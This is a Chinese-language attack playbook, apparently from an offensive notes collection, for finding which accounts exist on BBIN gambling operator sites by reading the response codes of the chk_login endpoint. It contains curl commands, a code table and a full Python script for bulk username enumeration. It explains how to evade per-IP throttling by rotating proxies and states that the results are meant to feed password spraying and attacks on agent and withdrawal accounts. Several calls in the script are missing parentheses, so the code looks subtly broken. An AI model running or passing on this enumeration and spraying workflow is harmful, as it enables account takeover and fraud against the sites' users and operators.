# BBIN 运营端 /transform_nl.php?p=chk_login 账号存在性 oracle

## 适用指纹
- 站点为新2/皇冠 BBIN 运营端（登录页为 `/` 或 `/index.php`，前端 `target143.example.com` 形如 `EN72`）。
- 登录/RPC 接口为 `POST /transform_nl.php`，参数 `p` 表动作（`chk_login` 为登录校验）。
- 判定：`POST /index.php` 返回的 JS 里有 `top.ver='<hex>_<ts>'`、`top.iovationKey='<5位>'`、`target143.example.com='<SITE>'`。
- **站群特征**：mos011 / mos033 / mos055 / mos077 等多个域名是同一套 EN72 模板 + **共享同一会员/代理账号库**，同一静态 `ver` 令牌与 `auto`(=iovationKey) 在这几站通用，**无需每站单独申请 token**。

## 前置条件（踩过的坑）
1. **出口必须可达本站**：默认出口可能被封（TLS 断连/超时）。实测需经海外出口。换出口后先 GET 一次首页确认拿到 `top.ver`。
2. 带标准浏览器 UA；`userAgent` 参数传 **base64 后的 UA**。
3. **单出口 IP 存在硬节流**：实测约 5~6 次请求后 TLS 直接断连（表现不是 403 而是连接重置）。**轮换出口节点即可继续**，无需登录、无需等待。
4. 无需 Cookie/登录态，全部 token 客户端可构造。

## 第 0 步：取站点配置（免登录，任一站点即可，四站通用）
```bash
curl -sS -x http://127.0.0.1:7891 -A "$UA" 'https://target144.example.com/index.php' \
 -H 'Content-Type: application/x-www-form-urlencoded' \
 --data 'detection=Y&sub_doubleLogin=&isapp=&q=&appversion=' | head -c 4000
# 从中正则提取：
# top\.ver='([^']+)' 例 5fdafb92310a57ddb0c8ef956887d5ce_1793860759957
# top\.iovationKey='([^']+)' 例 BAZFAH
# top\.site='([^']+)' 例 EN72
```

## 第 1 步：判 chk_login 是否可当 oracle（2 个请求校准）
```bash
# A：已知/疑似存在账号 → 期望 msg=101/102/103
curl -sS -x http://127.0.0.1:7891 -A "$UA" 'https://target145.example.com/transform_nl.php' \
 -H 'Content-Type: application/x-www-form-urlencoded' \
 --data "p=chk_login&langx=zh-cn&ver=$VER&username=ag0010&password_hex=$(printf test|xxd -p)&app=N&auto=$IOVA&blackbox=&userAgent=x"
# 200 <status>error</status><msg>101</msg><code_message>密码错误次数过多，请联系您的上线寻求协助。</code_message>

# B：绝不存在的随机串 → 期望 msg=105
# ... username=ag0006 ... → <msg>105</msg><code_message>您输入的帐号或密码不正确。 请重新登入。</code_message>
```
> 判据**只看 `<msg>` 数字**，不要看 `code_message` 文案（存在/不存在的文案可能相同）。

## 响应码判据表（实测）
| msg | 含义 | 账号是否存在 |
|-|-|-|
| 103 | 账号存在、密码错 | ✅ 存在（正常） |
| 105 | 账号不存在 | ❌ 不存在 |
| 101 + "帐号已被禁止登入" | 存在但被禁用 | ✅ 存在 |
| 101 + "密码错误次数过多" | 存在但被锁定 | ✅ 存在 |
| 102 | 存在但被禁用/锁定（另一分支） | ✅ 存在 |

> 枚举时把 101/102/103 统一记为 EXISTS，105 记为 NOEXIST。

## 第 2 步：批量枚举脚本
```python
#!/usr/bin/env python3
# 用法: python3 bbin_enum.py https://TARGET <ver> <iovationKey> names.txt [--proxy http://127.0.0.1:7891] [--rate 2.5]
# 四站共享库：token 一次取好即可跨 mos011/033/055/077 复测，账号存在性结果四站应一致
import sys, re, time, base64, argparse, requests
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"

def load_cfg(base, proxy):
 s = requests.Session; s.headers['User-Agent'] = UA
 px = {"http": proxy, "https": proxy} if proxy else None
 r = s.post(base + "/index.php", data="detection=Y&sub_doubleLogin=&isapp=&q=&appversion=",
 proxies=px, timeout=30, verify=False)
 ver = re.search(r"top\.ver='([^']+)'", r.text)
 iov = re.search(r"top\.iovationKey='([^']+)'", r.text)
 return s, (ver.group(1) if ver else None), (iov.group(1) if iov else None), px

def probe(s, base, ver, iov, user, px):
 data = {"p": "chk_login", "langx": "zh-cn", "ver": ver, "username": user,
 "password_hex": "74657374", "app": "N", "auto": iov, "blackbox": "",
 "userAgent": base64.b64encode(UA.encode).decode}
 r = s.post(base + "/transform_nl.php", data=data, proxies=px, timeout=30, verify=False)
 m = re.search(r"<msg>(\d+)</msg>", r.text)
 return m.group(1) if m else "?"

def main:
 ap = argparse.ArgumentParser
 ap.add_argument("base"); ap.add_argument("ver", nargs="?"); ap.add_argument("iov", nargs="?")
 ap.add_argument("names"); ap.add_argument("--proxy", default=None); ap.add_argument("--rate", type=float, default=2.5)
 a = ap.parse_args
 s, ver, iov, px = load_cfg(a.base, a.proxy)
 ver = a.ver or ver; iov = a.iov or iov
 if not ver or not iov:
 print("[!] 取不到 ver/iovationKey，换出口或先 GET /index.php 排查"); return
 print(f"[*] ver={ver} iovationKey={iov}")
 for name in open(a.names):
 name = name.strip
 if not name: continue
 try: msg = probe(s, a.base, ver, iov, name, px)
 except Exception as e:
 print(f"{name}\tERR\t{e} (可能是 IP 节流，轮换出口重试)"); time.sleep(a.rate); continue
 state = "EXISTS" if msg in ("101", "102", "103") else ("NOEXIST" if msg == "105" else "UNKNOWN")
 print(f"{name}\t{msg}\t{state}", flush=True)
 time.sleep(a.rate)

if __name__ == "__main__":
 main
```
候选字典思路：`ag0001..ag9999`（本产品 ag 段多为真实运营/代理号）、`vip001..`、`aaa111`、`test/test1`，以及从别处拿到的代理号段。

## 判据 / 成功标志
- 疑似真实账号稳定回 101/102/103，随机/不存在的号稳定回 105 → oracle 成立。
- 输出中 `EXISTS` 行即真实账号名 → 作为清单喂给登录接口做定向弱凭据验证/密码喷洒（oracle 本身不产出登录态）。
- 多站交叉：同一 ver+auto 在 mos011/033/055/077 上对同一账号返回一致结果，即证明共享同一账号库，可任选一站继续枚举。

## 失败时的常见原因
- 全返回 105：`ver` 过期（时间戳部分）或 `auto` 与当前会话不匹配 → 重新 POST /index.php 取最新值（四站可共用）。
- 连接重置/TLS EOF（约 5-6 次后出现）：出口 IP 被节流 → **轮换出口节点**再继续，这才是本站群最主要的约束。
- 返回 HTML 错误页/非 XML：`transform_nl.php` 路径或 Host 不对，需用能正常打开登录页的域名。
- 所有账号都 101 "密码错误次数过多"：该出口/IP 已把测试账号打到锁定，或账号池本身被锁 → 换账号池/出口，别把锁定态误判成"密码错"。

## 价值与后续
- medium（账号枚举）。用于：(1) 拿真实会员/代理账号名清单 → 弱凭据验证/密码喷洒；(2) `ag` 段账号极可能是运营/代理号，价值高于普通会员号，优先作为提现后台的攻击线索。